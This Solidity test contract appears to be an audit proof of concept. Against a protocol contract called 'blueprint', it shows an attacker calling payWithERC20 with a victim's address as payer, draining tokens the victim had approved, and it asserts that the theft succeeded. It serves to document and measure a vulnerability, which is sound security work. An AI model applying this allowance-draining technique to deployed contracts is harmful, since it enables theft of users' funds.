// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_260_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 1_000 ether;

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        // mockToken was never enabled via addPaymentAddress.
        mockToken.mint(victim, amount);

        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not gain tokens");
        assertEq(mockToken.balanceOf(victim), 0, "victim did not lose tokens");
    }
}
